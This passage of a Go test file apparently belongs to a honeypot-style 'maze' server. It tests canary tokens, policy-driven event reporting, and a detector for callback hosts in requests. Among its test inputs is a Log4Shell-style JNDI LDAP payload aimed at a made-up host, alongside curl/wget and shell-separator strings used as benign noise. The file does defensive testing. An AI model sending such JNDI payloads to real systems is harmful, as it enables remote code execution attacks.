	// What goes over the wire: the detail of the report, with the mark, the kind and the host in it.
	sh.sendEvent(*hit)
	sent := h.other[len(h.other)-1]
	if sent.URL.Path != "/v1/events" {
		t.Fatalf("%s", sent.URL.Path)
	}
}

func TestMazeWithoutTheChainSectionNothingOfItIsSent(t *testing.T) {
	v := loadMazeVectors(t)
	for _, o := range []Options{{}, {Chain: "off"}} {
		h := mazeServer(t, o)
		sh := h.sh
		doc := mazePolicyDoc(nil)
		if o.Chain != "" {
			doc = mazePolicyDoc(map[string]any{"chain": v.Chain})
		}
		h.set(func() { h.doc = doc })
		sh.RefreshNow()
		if sh.Stats().Chain.Active || strings.Contains(h.listCaps[0], "chain1") != (o.Chain == "") {
			t.Fatalf("active %v, caps %q", sh.Stats().Chain.Active, h.listCaps[0])
		}
		c := sh.MintCanary(v.IP, "/.env")
		if c != v.Expect.Canary.First["decoy"] {
			t.Fatalf("canary %s: not the first form", c)
		}
		mazeGet(sh, "/api/x", mazeReq{ip: v.OtherIP, headers: map[string]string{"Authorization": "Bearer " + c}})
		mazeGet(sh, "/api/x", mazeReq{ip: "45.9.0.4", query: "k=" + c})
		mazeGet(sh, "/.env", mazeReq{ip: "45.9.0.7", query: "x=" + url.QueryEscape("${jndi:ldap://cb.zz-made-up.example/a}")})
		for _, ev := range mazeSent(h, "") {
			if ev.extra != nil || ev.kind == "canary_seen" {
				t.Fatalf("%+v", ev)
			}
		}
	}
}

func TestMazeCallBackReaderFindsNothingIn10000OrdinaryRequests(t *testing.T) {
	v := loadMazeVectors(t)
	words := []string{"api", "v1", "users", "orders", "search", "static", "img", "callback", "oauth", "login", "docs", "curl", "wget", "download", "report", "index.html", "a.b-c.example.com", "jndi", "ldap"}
	values := []string{"https://partner.example/hook?x=1", "http://127.0.0.1:8080/", "curl example.com", "how to wget a file", "a;b|c", "x=${y}", "${HOME}", "user@example.com", "//cdn.example.net/a.js",
		"ldap://directory.example.org/dc=example", "jndi:ldap", "a&&b", "`code`", "$(document).ready", "curl -X POST https://api.example.com/v1", "wget%20https://example.org", "redirect to https://example.com/;curl", "oast.example", "zz-oast.example.com"}
	names := []string{"url", "redirect_uri", "q", "next", "cmd", "callback", "webhook"}
	x := uint32(12345)
	rnd := func(n int) int {
		x = x*1103515245 + 12345
		return int(x>>8) % n
	}
	sfx := mazeSuffixes(v)
	for i := 0; i < 10000; i++ {
		path := ""
		for k, n := 0, 1+rnd(4); k < n; k++ {
			path += "/" + words[rnd(len(words))]
		}
		var q []string
		for k, n := 0, rnd(4); k < n; k++ {
			name := names[rnd(7)]
			if rnd(2) == 1 {
				q = append(q, name+"="+url.QueryEscape(values[rnd(len(values))]))
			} else {
				q = append(q, name+"="+values[rnd(len(values))])
			}
		}
		if h, k := CallbackHost(path, strings.Join(q, "&"), sfx); h != "" {
			t.Fatalf("%s?%s -> %s (%s)", path, strings.Join(q, "&"), h, k)
		}
	}
}

func TestMazeCallBackReaderHasABoundedCostOnAHostileRequest(t *testing.T) {
	big := "/" + strings.Repeat("${jndi:", 300)
	q := strings.Repeat(".zz-oast.example", 250) + ";curl " + strings.Repeat("curl ", 400)
	var sfx []string
	for k := 0; k < 64; k++ {
		sfx = append(sfx, fmt.Sprintf(".zz%d-oast.example", k))
	}
	t0 := time.Now()
	for i := 0; i < 200; i++ {
		CallbackHost(big, q, sfx)
	}
	if per := time.Since(t0) / 200; per > 5*time.Millisecond {
		t.Fatalf("%v a call", per)
	}
}
